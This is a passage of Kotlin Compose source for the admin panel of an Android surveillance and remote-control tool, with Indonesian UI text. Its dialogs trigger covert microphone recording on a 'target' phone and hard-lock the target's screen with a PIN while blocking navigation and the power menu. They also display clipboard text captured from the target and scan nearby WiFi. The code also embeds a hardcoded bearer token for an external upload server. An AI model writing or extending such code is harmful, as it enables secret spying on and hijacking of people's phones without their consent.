                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.padding(22.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(56.dp).clip(CircleShape)
                            .background(Color(0xFFE91E63).copy(alpha = 0.2f), CircleShape)
                            .border(1.5.dp, Color(0xFFE91E63), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Mic, contentDescription = null, tint = Color(0xFFE91E63), modifier = Modifier.size(30.dp))
                    }

                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Rekam Suara", style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold), color = Color.White)
                    Text(text = "Rekam suara lingkungan sekitar mikrofon target secara diam-diam (max 60 detik)", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f), textAlign = TextAlign.Center)

                    Spacer(modifier = Modifier.height(16.dp))

                    // Pilihan Durasi Preset: 10s, 30s, 60s
                    Text(text = "Pilih Durasi Rekaman:", style = MaterialTheme.typography.bodySmall.copy(fontWeight = FontWeight.SemiBold), color = Color.White.copy(alpha = 0.9f), modifier = Modifier.fillMaxWidth())
                    Spacer(modifier = Modifier.height(8.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                        listOf(10, 30, 60).forEach { dur ->
                            val isSelected = recordDurationSelected == dur && customRecordDurationInput.isEmpty()
                            Box(
                                modifier = Modifier
                                    .weight(1f)
                                    .clip(RoundedCornerShape(12.dp))
                                    .background(if (isSelected) Color(0xFFE91E63) else Color.White.copy(alpha = 0.12f))
                                    .border(1.dp, if (isSelected) Color(0xFFFF4081) else Color.White.copy(alpha = 0.2f), RoundedCornerShape(12.dp))
                                    .clickable {
                                        recordDurationSelected = dur
                                        customRecordDurationInput = ""
                                    }
                                    .padding(vertical = 10.dp),
                                contentAlignment = Alignment.Center
                            ) {
                                Text(
                                    text = "${dur}s",
                                    color = Color.White,
                                    fontWeight = if (isSelected) FontWeight.Bold else FontWeight.Medium,
                                    fontSize = 13.sp
                                )
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(12.dp))

                    // Input Custom Durasi (5 - 60 Detik)
                    Box(
                        modifier = Modifier
                            .fillMaxWidth()
                            .clip(RoundedCornerShape(14.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.25f), RoundedCornerShape(14.dp))
                            .padding(horizontal = 14.dp, vertical = 10.dp)
                    ) {
                        if (customRecordDurationInput.isEmpty()) {
                            Text(
                                text = "Atau ketik durasi kustom (5 - 60 detik)...",
                                color = Color.White.copy(alpha = 0.45f),
                                style = MaterialTheme.typography.bodySmall
                            )
                        }
                        BasicTextField(
                            value = customRecordDurationInput,
                            onValueChange = { input ->
                                val filtered = input.filter { it.isDigit() }
                                if (filtered.isEmpty() || (filtered.toIntOrNull() ?: 0) <= 60) {
                                    customRecordDurationInput = filtered
                                    filtered.toIntOrNull()?.let { recordDurationSelected = it }
                                }
                            },
                            textStyle = MaterialTheme.typography.bodySmall.copy(color = Color.White),
                            modifier = Modifier.fillMaxWidth()
                        )
                    }

                    Spacer(modifier = Modifier.height(16.dp))

                    // Status Rekaman Sedang Berjalan
                    if (isRecordingInProgress) {
                        Box(
                            modifier = Modifier
                                .fillMaxWidth()
                                .clip(RoundedCornerShape(14.dp))
                                .background(Color(0xFFE91E63).copy(alpha = 0.2f))
                                .border(1.dp, Color(0xFFE91E63).copy(alpha = 0.5f), RoundedCornerShape(14.dp))
                                .padding(12.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Row(verticalAlignment = Alignment.CenterVertically, horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                                Icon(Icons.Outlined.Mic, contentDescription = null, tint = Color(0xFFFF4081), modifier = Modifier.size(18.dp))
                                Text(
                                    text = "Sedang Merekam... Sisa $recordingRemainingSeconds detik",
                                    color = Color.White,
                                    fontSize = 12.sp,
                                    fontWeight = FontWeight.Bold
                                )
                            }
                        }
                        Spacer(modifier = Modifier.height(16.dp))
                    }

                    // Tampilan Pemutar Audio Rekaman Terbaru (Hanya Muncul Saat Audio Ada)
                    if (latestAudioRecordBase64 != null) {
                        LiquidGlassCard(
                            modifier = Modifier.fillMaxWidth(),
                            shape = RoundedCornerShape(14.dp)
                        ) {
                            Column(modifier = Modifier.padding(12.dp)) {
                                Row(
                                    modifier = Modifier.fillMaxWidth(),
                                    verticalAlignment = Alignment.CenterVertically,
                                    horizontalArrangement = Arrangement.SpaceBetween
                                ) {
                                    Row(verticalAlignment = Alignment.CenterVertically, horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                                        Icon(Icons.Outlined.Audiotrack, contentDescription = null, tint = Color(0xFF4DD0E1), modifier = Modifier.size(20.dp))
                                        Column {
                                            Text(
                                                text = if (isAudioPlaying) "Sedang Diputar..." else "Rekaman Suara Siap",
                                                color = Color.White,
                                                fontSize = 12.sp,
                                                fontWeight = FontWeight.Bold
                                            )
                                            val timeStr = java.text.SimpleDateFormat("HH:mm:ss", java.util.Locale.getDefault()).format(java.util.Date(latestAudioRecordTimestamp))
                                            Text(text = "Otomatis diputar • $timeStr", color = Color.White.copy(alpha = 0.6f), fontSize = 10.sp)
                                        }
                                    }

                                    // Tombol Play / Pause Audio
                                    Box(
                                        modifier = Modifier
                                            .size(36.dp)
                                            .clip(CircleShape)
                                            .background(if (isAudioPlaying) Color(0xFFE91E63).copy(alpha = 0.25f) else Color(0xFF00E676).copy(alpha = 0.25f))
                                            .border(1.dp, if (isAudioPlaying) Color(0xFFE91E63) else Color(0xFF00E676), CircleShape)
                                            .clickable {
                                                if (isAudioPlaying) {
                                                    try { recordMediaPlayer.pause() } catch (_: Exception) {}
                                                    isAudioPlaying = false
                                                } else {
                                                    try {
                                                        val audioBytes = Base64.decode(latestAudioRecordBase64, Base64.DEFAULT)
                                                        val tempAudioFile = java.io.File(context.cacheDir, "play_record_temp.m4a")
                                                        tempAudioFile.writeBytes(audioBytes)
                                                        recordMediaPlayer.reset()
                                                        recordMediaPlayer.setDataSource(tempAudioFile.absolutePath)
                                                        recordMediaPlayer.prepare()
                                                        recordMediaPlayer.start()
                                                        isAudioPlaying = true
                                                        recordMediaPlayer.setOnCompletionListener {
                                                            isAudioPlaying = false
                                                        }
                                                    } catch (e: Exception) {
                                                    }
                                                }
                                            },
                                        contentAlignment = Alignment.Center
                                    ) {
                                        Icon(
                                            imageVector = if (isAudioPlaying) Icons.Outlined.Stop else Icons.Outlined.PlayArrow,
                                            contentDescription = "Play/Stop",
                                            tint = if (isAudioPlaying) Color(0xFFE91E63) else Color(0xFF00E676),
                                            modifier = Modifier.size(20.dp)
                                        )
                                    }
                                }
                            }
                        }
                        Spacer(modifier = Modifier.height(16.dp))
                    }

                    // Tombol Aksi: Mulai Rekam & Tutup
                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                val dur = recordDurationSelected.coerceIn(5, 60)
                                latestAudioRecordBase64 = null
                                coroutineScope.launch {
                                    isRecordingInProgress = true
                                    recordingRemainingSeconds = dur
                                    deviceRepository.recordAudio(adminUid, device.id, dur)

                                    // Countdown timer di UI
                                    for (s in dur downTo 1) {
                                        recordingRemainingSeconds = s
                                        kotlinx.coroutines.delay(1000L)
                                    }
                                    recordingRemainingSeconds = 0
                                    isRecordingInProgress = false
                                }
                            },
                            enabled = !isRecordingInProgress,
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFE91E63))
                        ) {
                            Icon(Icons.Outlined.Mic, contentDescription = null, tint = Color.White, modifier = Modifier.size(18.dp))
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(
                                text = if (isRecordingInProgress) "MEREKAM..." else "REKAM",
                                fontWeight = FontWeight.Bold,
                                fontSize = 13.sp,
                                maxLines = 1,
                                color = Color.White
                            )
                        }

                        Button(
                            onClick = {
                                if (isAudioPlaying) {
                                    try { recordMediaPlayer.stop() } catch (_: Exception) {}
                                    isAudioPlaying = false
                                }
                                showRecordAudioDialog = false
                            },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                            border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                        ) {
                            Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium)
                        }
                    }
                }
            }
        }
    }

    // 8B-2. DIALOG LOCKER (KUNCI LAYAR TARGET DENGAN PIN 6 DIGIT)
    if (showLockerDialog) {
        Dialog(onDismissRequest = { showLockerDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier
                            .size(56.dp)
                            .background(Color(0xFFFF5722).copy(alpha = 0.2f), CircleShape)
                            .border(1.dp, Color(0xFFFF5722).copy(alpha = 0.5f), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(
                            Icons.Outlined.Lock,
                            contentDescription = null,
                            tint = Color(0xFFFF5722),
                            modifier = Modifier.size(28.dp)
                        )
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Text(
                        text = "LOCKER - Kunci Layar",
                        style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold),
                        color = Color.White
                    )
                    Spacer(modifier = Modifier.height(4.dp))
                    Text(
                        text = "Hard lock: target tidak bisa keluar dari panel/navigasi. Target membuka dengan PIN yang kamu set, atau kamu buka paksa dari sini.",
                        style = MaterialTheme.typography.bodySmall,
                        color = Color.White.copy(alpha = 0.7f),
                        textAlign = androidx.compose.ui.text.style.TextAlign.Center
                    )

                    Spacer(modifier = Modifier.height(18.dp))

                    // Status Indikator (Modern Cyber Liquid Glass Capsule)
                    val isLocked = lockerStatus == "locked"
                    val statusThemeColor = if (isLocked) Color(0xFFFF5722) else Color(0xFF00E676)
                    Box(
                        modifier = Modifier
                            .fillMaxWidth()
                            .clip(RoundedCornerShape(16.dp))
                            .background(statusThemeColor.copy(alpha = 0.12f))
                            .border(1.dp, statusThemeColor.copy(alpha = 0.35f), RoundedCornerShape(16.dp))
                            .padding(vertical = 11.dp, horizontal = 16.dp),
                        contentAlignment = Alignment.Center
                    ) {
                        Row(
                            verticalAlignment = Alignment.CenterVertically,
                            horizontalArrangement = Arrangement.Center
                        ) {
                            Box(
                                modifier = Modifier
                                    .size(24.dp)
                                    .background(statusThemeColor.copy(alpha = 0.2f), CircleShape),
                                contentAlignment = Alignment.Center
                            ) {
                                Icon(
                                    imageVector = if (isLocked) Icons.Outlined.Lock else Icons.Outlined.LockOpen,
                                    contentDescription = null,
                                    tint = statusThemeColor,
                                    modifier = Modifier.size(14.dp)
                                )
                            }
                            Spacer(modifier = Modifier.width(10.dp))
                            Text(
                                text = if (isLocked) "Layar Sedang Terkunci" else "Perangkat Terbuka Normal",
                                style = MaterialTheme.typography.bodyMedium.copy(
                                    fontWeight = FontWeight.Bold,
                                    letterSpacing = 0.3.sp
                                ),
                                color = statusThemeColor
                            )
                        }
                    }

                    Spacer(modifier = Modifier.height(18.dp))

                    // Info Hard Lock
                    Box(
                        modifier = Modifier
                            .fillMaxWidth()
                            .clip(RoundedCornerShape(14.dp))
                            .background(Color(0x1AFF5722))
                            .border(1.dp, Color(0x66FF5722), RoundedCornerShape(14.dp))
                            .padding(12.dp)
                    ) {
                        Text(
                            text = "Back, Home, Recents, panel notifikasi, panel kontrol, dan menu power diblokir. Target bisa membuka sendiri dengan PIN di bawah, atau kamu buka paksa dari sini.",
                            color = Color.White.copy(alpha = 0.75f),
                            fontSize = 11.sp,
                            lineHeight = 16.sp
                        )
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    // Input PIN 6 Digit untuk target membuka sendiri
                    Column(
                        modifier = Modifier.fillMaxWidth(),
                        horizontalAlignment = Alignment.CenterHorizontally
                    ) {
                        Row(
                            modifier = Modifier.fillMaxWidth(),
                            horizontalArrangement = Arrangement.SpaceBetween,
                            verticalAlignment = Alignment.CenterVertically
                        ) {
                            Text(
                                text = "PIN Unlock Target (6 Digit):",
                                style = MaterialTheme.typography.bodySmall.copy(fontWeight = FontWeight.SemiBold),
                                color = Color.White.copy(alpha = 0.8f)
                            )
                            Text(
                                text = "${lockerPinInput.length} / 6",
                                style = MaterialTheme.typography.bodySmall.copy(fontWeight = FontWeight.Bold),
                                color = if (lockerPinInput.length == 6) Color(0xFF00E676) else Color(0xFFFF5722)
                            )
                        }

                        Spacer(modifier = Modifier.height(8.dp))

                        val focusRequester = remember { FocusRequester() }
                        Box(
                            modifier = Modifier
                                .fillMaxWidth()
                                .clip(RoundedCornerShape(16.dp))
                                .background(Color(0x18FFFFFF))
                                .border(
                                    1.dp,
                                    if (lockerPinInput.length == 6) Color(0xFF00E676).copy(alpha = 0.6f)
                                    else Color(0xFFFF5722).copy(alpha = 0.45f),
                                    RoundedCornerShape(16.dp)
                                )
                                .clickable { focusRequester.requestFocus() }
                                .padding(vertical = 12.dp, horizontal = 14.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Row(
                                horizontalArrangement = Arrangement.spacedBy(10.dp),
                                verticalAlignment = Alignment.CenterVertically
                            ) {
                                repeat(6) { idx ->
                                    val isFilled = idx < lockerPinInput.length
                                    val digitChar = if (isFilled) lockerPinInput[idx].toString() else ""
                                    Box(
                                        modifier = Modifier
                                            .size(34.dp)
                                            .clip(RoundedCornerShape(9.dp))
                                            .background(
                                                if (isFilled) Color(0xFFFF5722).copy(alpha = 0.25f)
                                                else Color.White.copy(alpha = 0.08f)
                                            )
                                            .border(
                                                1.5.dp,
                                                if (isFilled) Color(0xFFFF5722) else Color.White.copy(alpha = 0.25f),
                                                RoundedCornerShape(9.dp)
                                            ),
                                        contentAlignment = Alignment.Center
                                    ) {
                                        Text(
                                            text = digitChar,
                                            style = MaterialTheme.typography.titleMedium.copy(
                                                fontWeight = FontWeight.Bold,
                                                fontSize = 17.sp
                                            ),
                                            color = if (isFilled) Color.White else Color.Transparent
                                        )
                                    }
                                }
                            }

                            BasicTextField(
                                value = lockerPinInput,
                                onValueChange = { input: String ->
                                    val digitsOnly = input.filter { ch: Char -> ch.isDigit() }
                                    if (digitsOnly.length <= 6) lockerPinInput = digitsOnly
                                },
                                singleLine = true,
                                keyboardOptions = androidx.compose.foundation.text.KeyboardOptions(
                                    keyboardType = androidx.compose.ui.text.input.KeyboardType.NumberPassword
                                ),
                                textStyle = androidx.compose.ui.text.TextStyle(color = Color.Transparent),
                                cursorBrush = androidx.compose.ui.graphics.SolidColor(Color.Transparent),
                                modifier = Modifier
                                    .fillMaxWidth()
                                    .focusRequester(focusRequester)
                            )
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    // Input Teks Passcode Kustom (Ganti "Enter Passcode")
                    Column(modifier = Modifier.fillMaxWidth()) {
                        Text(
                            text = "Teks Judul Layar Kunci:",
                            style = MaterialTheme.typography.bodySmall.copy(fontWeight = FontWeight.SemiBold),
                            color = Color.White.copy(alpha = 0.8f)
                        )
                        Spacer(modifier = Modifier.height(6.dp))
                        Box(
                            modifier = Modifier
                                .fillMaxWidth()
                                .clip(RoundedCornerShape(14.dp))
                                .background(Color(0x22FFFFFF))
                                .border(1.dp, Color.White.copy(alpha = 0.25f), RoundedCornerShape(14.dp))
                                .padding(horizontal = 14.dp, vertical = 10.dp)
                        ) {
                            if (lockerPromptInput.isEmpty()) {
                                Text(
                                    text = "Default: Perangkat Terkunci",
                                    color = Color.White.copy(alpha = 0.45f),
                                    style = MaterialTheme.typography.bodyMedium
                                )
                            }
                            BasicTextField(
                                value = lockerPromptInput,
                                onValueChange = { lockerPromptInput = it },
                                singleLine = true,
                                textStyle = MaterialTheme.typography.bodyMedium.copy(
                                    color = Color.White,
                                    fontSize = 14.sp
                                ),
                                modifier = Modifier.fillMaxWidth()
                            )
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    // Kustom Ikon / GIF (Ganti Emoji Kunci)
                    Column(modifier = Modifier.fillMaxWidth()) {
                        Text(
                            text = "Gambar / GIF Pengganti Emoji Kunci:",
                            style = MaterialTheme.typography.bodySmall.copy(fontWeight = FontWeight.SemiBold),
                            color = Color.White.copy(alpha = 0.8f)
                        )
                        Spacer(modifier = Modifier.height(6.dp))

                        // URL Input
                        Box(
                            modifier = Modifier
                                .fillMaxWidth()
                                .clip(RoundedCornerShape(14.dp))
                                .background(Color(0x22FFFFFF))
                                .border(1.dp, Color.White.copy(alpha = 0.25f), RoundedCornerShape(14.dp))
                                .padding(horizontal = 14.dp, vertical = 10.dp)
                        ) {
                            if (lockerIconUrlInput.isEmpty()) {
                                Text(
                                    text = "URL Gambar PNG/GIF...",
                                    color = Color.White.copy(alpha = 0.45f),
                                    style = MaterialTheme.typography.bodySmall
                                )
                            }
                            BasicTextField(
                                value = lockerIconUrlInput,
                                onValueChange = { lockerIconUrlInput = it },
                                singleLine = true,
                                textStyle = MaterialTheme.typography.bodySmall.copy(color = Color.White),
                                modifier = Modifier.fillMaxWidth()
                            )
                        }

                        Spacer(modifier = Modifier.height(8.dp))

                        // File Picker Button dari Galeri
                        Box(
                            modifier = Modifier
                                .fillMaxWidth()
                                .clip(RoundedCornerShape(12.dp))
                                .background(Color(0x1AFFFFFF))
                                .border(1.dp, Color(0xFFFF5722).copy(alpha = 0.35f), RoundedCornerShape(12.dp))
                                .clickable {
                                    lockerIconPickerLauncher.launch(arrayOf("image/*"))
                                }
                                .padding(horizontal = 12.dp, vertical = 8.dp)
                        ) {
                            Row(verticalAlignment = Alignment.CenterVertically) {
                                Icon(Icons.Outlined.Folder, contentDescription = null, tint = Color(0xFFFF5722), modifier = Modifier.size(18.dp))
                                Spacer(modifier = Modifier.width(8.dp))
                                Text(
                                    text = selectedLockerIconName ?: "Atau Pilih PNG/GIF dari Storage HP",
                                    color = if (selectedLockerIconName != null) Color.White else Color.White.copy(alpha = 0.7f),
                                    fontSize = 12.sp,
                                    maxLines = 1
                                )
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(20.dp))

                    // Tombol Kunci Sekarang
                    Button(
                        onClick = {
                            if (lockerPinInput.length != 6) return@Button
                            run {
                                coroutineScope.launch {
                                    var finalIconUrl = lockerIconUrlInput.trim()
                                    val iconUri = selectedLockerIconUri

                                    // Upload ke backend server (tanpa membebani Firebase) jika admin memilih file lokal
                                    if (iconUri != null && finalIconUrl.isEmpty()) {
                                        isLockerIconUploading = true
                                        kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
                                            try {
                                                val bytes = context.contentResolver.openInputStream(iconUri)?.use { it.readBytes() }
                                                if (bytes != null) {
                                                    val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
                                                    val uploadUrl = "https://fuckk.my.id/api/wallpaper-upload"
                                                    val url = java.net.URL(uploadUrl)
                                                    val conn = url.openConnection() as java.net.HttpURLConnection
                                                    conn.requestMethod = "POST"
                                                    conn.setRequestProperty("Content-Type", "application/json")
                                                    conn.setRequestProperty("Authorization", "Bearer sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                                                    conn.doOutput = true
                                                    conn.connectTimeout = 12000
                                                    conn.readTimeout = 15000

                                                    val reqBody = org.json.JSONObject().apply {
                                                        put("base64", b64)
                                                        put("fileName", selectedLockerIconName ?: "icon.png")
                                                    }
                                                    java.io.OutputStreamWriter(conn.outputStream).use { it.write(reqBody.toString()) }
                                                    if (conn.responseCode in 200..299) {
                                                        val respStr = conn.inputStream.bufferedReader().use { it.readText() }
                                                        val respJson = org.json.JSONObject(respStr)
                                                        finalIconUrl = respJson.optString("wallpaperUrl")
                                                    }
                                                    conn.disconnect()
                                                }
                                            } catch (_: Exception) {}
                                        }
                                        isLockerIconUploading = false
                                    }

                                    deviceRepository.lockDevice(
                                        adminUid,
                                        device.id,
                                        lockerPinInput,
                                        lockerPromptInput.ifEmpty { "Perangkat Terkunci" },
                                        finalIconUrl
                                    )
                                    lockerStatus = "locked"
                                }
                            }
                        },
                        modifier = Modifier
                            .fillMaxWidth()
                            .height(48.dp),
                        shape = RoundedCornerShape(16.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF5722)),
                        enabled = !isLockerIconUploading && lockerPinInput.length == 6
                    ) {
                        if (isLockerIconUploading) {
                            CircularProgressIndicator(modifier = Modifier.size(20.dp), color = Color.White, strokeWidth = 2.dp)
                            Spacer(modifier = Modifier.width(8.dp))
                            Text(text = "Mengunggah Ikon...", fontSize = 13.sp, color = Color.White)
                        } else {
                            Icon(Icons.Outlined.Lock, contentDescription = null, tint = Color.White, modifier = Modifier.size(18.dp))
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(text = "KUNCI PERMANEN", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.White)
                        }
                    }

                    Spacer(modifier = Modifier.height(10.dp))

                    // Baris Tombol Force Unlock & Tutup
                    Row(
                        modifier = Modifier.fillMaxWidth(),
                        horizontalArrangement = Arrangement.spacedBy(10.dp)
                    ) {
                        Button(
                            onClick = {
                                coroutineScope.launch {
                                    deviceRepository.unlockDevice(adminUid, device.id)
                                    lockerStatus = "unlocked"
                                }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF4CAF50).copy(alpha = 0.85f))
                        ) {
                            Text(text = "Buka Kunci (Admin)", fontWeight = FontWeight.SemiBold, fontSize = 12.sp, color = Color.White)
                        }

                        Button(
                            onClick = { showLockerDialog = false },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                            border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                        ) {
                            Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium)
                        }
                    }
                }
            }
        }
    }

    // 8C. DIALOG DATA CLIPBOARD (RIWAYAT TEKS SALINAN)
    if (showClipboardDialog) {
        Dialog(onDismissRequest = { showClipboardDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().height(480.dp),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(20.dp)
                ) {
                    Row(
                        modifier = Modifier.fillMaxWidth(),
                        verticalAlignment = Alignment.CenterVertically,
                        horizontalArrangement = Arrangement.SpaceBetween
                    ) {
                        Row(verticalAlignment = Alignment.CenterVertically) {
                            Box(
                                modifier = Modifier.size(42.dp).clip(CircleShape)
                                    .background(Color(0xFFAB47BC).copy(alpha = 0.25f), CircleShape)
                                    .border(1.dp, Color(0xFFAB47BC), CircleShape),
                                contentAlignment = Alignment.Center
                            ) {
                                Icon(Icons.Outlined.Assignment, contentDescription = null, tint = Color(0xFFCE93D8), modifier = Modifier.size(22.dp))
                            }
                            Spacer(modifier = Modifier.width(10.dp))
                            Column {
                                Text(text = "Riwayat Clipboard", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                                Text(text = "${clipboardList.size} teks tersalin dari target", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.65f))
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    if (clipboardList.isEmpty()) {
                        Box(
                            modifier = Modifier.fillMaxWidth().weight(1f),
                            contentAlignment = Alignment.Center
                        ) {
                            Text(
                                text = "Belum ada riwayat clipboard.\nSaat target menyalin teks di HP-nya, otomatis tersimpan di sini.",
                                color = Color.White.copy(alpha = 0.65f),
                                fontSize = 13.sp,
                                textAlign = TextAlign.Center
                            )
                        }
                    } else {
                        val sdf = remember { java.text.SimpleDateFormat("dd/MM HH:mm:ss", java.util.Locale.getDefault()) }
                        val clipboardMgr = androidx.compose.ui.platform.LocalClipboardManager.current
                        androidx.compose.foundation.lazy.LazyColumn(
                            modifier = Modifier.weight(1f),
                            verticalArrangement = Arrangement.spacedBy(8.dp)
                        ) {
                            items(items = clipboardList) { item ->
                                val text = item["text"] as? String ?: ""
                                val ts = (item["timestamp"] as? Number)?.toLong() ?: 0L
                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(14.dp))
                                        .background(Color.White.copy(alpha = 0.08f))
                                        .border(1.dp, Color.White.copy(alpha = 0.12f), RoundedCornerShape(14.dp))
                                        .padding(12.dp)
                                ) {
                                    Column {
                                        Row(
                                            modifier = Modifier.fillMaxWidth(),
                                            horizontalArrangement = Arrangement.SpaceBetween,
                                            verticalAlignment = Alignment.CenterVertically
                                        ) {
                                            Text(
                                                text = if (ts > 0) sdf.format(java.util.Date(ts)) else "",
                                                color = Color(0xFF80DEEA),
                                                fontSize = 10.sp,
                                                fontWeight = FontWeight.Medium
                                            )
                                            Box(
                                                modifier = Modifier
                                                    .clip(RoundedCornerShape(6.dp))
                                                    .background(Color.White.copy(alpha = 0.12f))
                                                    .clickable {
                                                        clipboardMgr.setText(androidx.compose.ui.text.AnnotatedString(text))
                                                    }
                                                    .padding(horizontal = 8.dp, vertical = 3.dp)
                                            ) {
                                                Row(
                                                    verticalAlignment = Alignment.CenterVertically,
                                                    horizontalArrangement = Arrangement.spacedBy(4.dp)
                                                ) {
                                                    Icon(Icons.Outlined.ContentCopy, contentDescription = null, tint = Color.White, modifier = Modifier.size(11.dp))
                                                    Text("Salin", color = Color.White, fontSize = 10.sp)
                                                }
                                            }
                                        }
                                        Spacer(modifier = Modifier.height(6.dp))
                                        Text(
                                            text = text,
                                            color = Color.White,
                                            fontSize = 13.sp,
                                            lineHeight = 18.sp
                                        )
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))
                    Button(
                        onClick = { showClipboardDialog = false },
                        modifier = Modifier.fillMaxWidth().height(44.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 9. DIALOG DATA WIFI SCAN
    if (showWifiScanDialog) {
        Dialog(onDismissRequest = { showWifiScanDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().fillMaxHeight(0.85f),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(modifier = Modifier.fillMaxSize().padding(20.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                        Box(
                            modifier = Modifier.size(44.dp).clip(CircleShape)
                                .background(Color(0xFF00E5FF).copy(alpha = 0.2f), CircleShape)
                                .border(1.5.dp, Color(0xFF00E5FF), CircleShape),
                            contentAlignment = Alignment.Center
                        ) {
                            Icon(Icons.Outlined.WifiTethering, contentDescription = null, tint = Color(0xFF00E5FF), modifier = Modifier.size(24.dp))
                        }
                        Spacer(modifier = Modifier.width(12.dp))
                        Column(modifier = Modifier.weight(1f)) {
                            Text(text = "Hasil Scan WiFi Sekitar", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                            Text(text = "${wifiScanList.size} Access Point terdeteksi", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f))
                        }
                        IconButton(
                            onClick = {
                                isWifiScanLoading = true
                                coroutineScope.launch {
                                    deviceRepository.requestDeviceData(adminUid, device.id, "GET_WIFI_SCAN")
                                }
                            },
                            modifier = Modifier.size(36.dp).clip(CircleShape).background(Color(0x22FFFFFF))
                        ) {
                            Icon(Icons.Outlined.Sync, contentDescription = "Refresh", tint = Color.White, modifier = Modifier.size(18.dp))
                        }
                    }

                    Spacer(modifier = Modifier.height(16.dp))

                    if (isWifiScanLoading) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            LiquidGlassLoadingContent(subMessage = "Memindai jaringan WiFi sekitar...")
                        }
                    } else if (wifiScanList.isEmpty()) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            Text(text = "Belum ada data scan WiFi.\nTekan refresh untuk memindai.", color = Color.White.copy(alpha = 0.6f), textAlign = TextAlign.Center)
                        }
                    } else {
                        Column(modifier = Modifier.weight(1f).verticalScroll(rememberScrollState()), verticalArrangement = Arrangement.spacedBy(8.dp)) {
                            wifiScanList.forEach { wifi ->
                                val ssid = wifi["ssid"]?.toString() ?: "-"
                                val bssid = wifi["bssid"]?.toString() ?: "-"
                                val level = wifi["level"]?.toString()?.toIntOrNull() ?: -100
                                val freq = wifi["frequency"]?.toString() ?: "-"
                                val cap = wifi["capabilities"]?.toString() ?: ""

                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(14.dp))
                                        .background(Color(0x18FFFFFF))
                                        .border(1.dp, Color.White.copy(alpha = 0.15f), RoundedCornerShape(14.dp))
                                        .padding(12.dp)
                                ) {
                                    Column {
                                        Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                                            Text(text = ssid, fontWeight = FontWeight.Bold, fontSize = 14.sp, color = Color.White, modifier = Modifier.weight(1f))
